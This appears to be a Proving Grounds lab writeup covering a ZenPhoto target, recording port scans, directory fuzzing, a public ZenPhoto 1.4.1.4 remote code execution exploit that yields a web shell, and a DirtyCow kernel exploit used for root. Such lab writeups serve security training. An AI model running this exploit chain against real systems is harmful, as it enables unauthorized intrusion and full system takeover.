# ZENPHOTO — Offsec Proving Grounds Writeup

---

## 1. Recon

### Target Information

| Field | Value |
|-------|-------|
| **IP Address** | `192.168.198.41` |
| **Hostname** | `N/A` |
| **Operating System** | Ubuntu |

---

## 2. Scanning

### Nmap — Port Discovery & Service Enumeration

> ⚠️ Full Nmap output not captured.

### Open Ports Summary

```
22/tcp   open  ssh     syn-ack ttl 61 OpenSSH 5.3p1 Debian 3ubuntu7 (Ubuntu Linux; protocol 2.0)
23/tcp   open  ipp     syn-ack ttl 61 CUPS 1.4
80/tcp   open  http    syn-ack ttl 61 Apache httpd 2.2.14 ((Ubuntu))
3306/tcp open  mysql   syn-ack ttl 61 MySQL (unauthorized)
```

---

## 3. Enumeration

```bash
# HTTP
80/tcp   open  http    syn-ack ttl 61 Apache httpd 2.2.14 ((Ubuntu))
---------------------------------------------------------------------------
-  sudo curl -vs $url | html2text
UNDER CONTRUCTION
- Fuzzing Files
index.html              [Status: 200, Size: 75, Words: 2, Lines: 5, Duration: 36ms]

- Fuzzing Folders
test                    [Status: 200, Size: 5015, Words: 345, Lines: 102, Duration: 355ms]
icons                   [Status: 200, Size: 72044, Words: 5070, Lines: 1003, Duration: 47ms]

- Found Version on Page source view-source:http://192.168.198.41/test/
- zenphoto version 1.4.1.4 


# MYSQL
3306/tcp open  mysql   syn-ack ttl 61 MySQL (unauthorized)
---------------------------------------------------------------------------

# TELNET
23/tcp   open  ipp     syn-ack ttl 61 CUPS 1.4
---------------------------------------------------------------------------

# SSH
22/tcp   open  ssh     syn-ack ttl 61 OpenSSH 5.3p1 Debian 3ubuntu7 (Ubuntu Linux; protocol 2.0)
-------------------------------------------------------------------------------------------------

```

---

## 4. Exploitation — Initial Foothold

```bash
# Exploit - ZenPhoto 1.4.1.4 - 'ajax_create_folder.php' Remote Code Execution | php/webapps/18083.php           
php 18083.php $ip /test/ 
zenphoto-shell# id                                                                            
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

---

## 5. Privilege Escalation

```bash
uname -a 
Linux offsecsrv 2.6.32-21-generic #32-Ubuntu SMP Fri Apr 16 08:10:02 UTC 2010 i686 GNU/Linux

# Kernel exploit dirtycow 2
- Exploit - https://www.exploit-db.com/exploits/40839
searchsploit -m 40839
mv 40839.c dirty.c

- Transfer dirty.c to Zenphoto machine
gcc -pthread dirty.c -o dirty -lcrypt
./dirty new password

sudo firefart
Password: newpassword

# root
```

---

## 6. Root / Administrator — Pwned! 🏴

> Root/Administrator shell obtained. See privilege escalation section for full chain.

---

*Writeup organized by: Recon → Scanning → Enumeration → Exploitation → Privilege Escalation → Root/Administrator*